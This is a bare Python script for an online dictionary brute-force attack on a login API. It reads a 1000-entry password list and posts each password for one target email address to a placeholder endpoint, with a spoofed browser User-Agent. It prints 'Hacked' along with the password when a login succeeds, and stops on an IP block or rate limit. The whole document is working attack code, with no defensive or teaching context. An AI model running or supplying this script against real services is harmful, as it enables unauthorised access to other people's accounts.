import requests

url = "https://example.com/api/login"
target = "example@gmail.com"

headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
    "Referer": "https://example.com/login",
    "Content-Type": "application/json",
    "Accept": "application/json"
}

session =  requests.Session()
session.get(url)

with open(r"1000passwords.txt","r") as f:
    passwords = f.readlines()
passwords = [p.strip().strip('"').strip("'") for p in passwords]

attempts = 0
for password in passwords:
    attempts +=1
    login_data = {
        "username":target,
        "password": password
    }
    response = session.post(url,json=login_data,headers=headers)
    if response.status_code == 200:
        print(f"Hacked: {password}")
        break
    elif response.status_code == 403:
        print("IP blocked")
        print(f"Attempts: {attempts}")
        break
    elif response.status_code == 429:
        print("Rate limit")
        print(f"Attempts: {attempts}")
        break
    else:
        print(f"Failed: {response.status_code}")
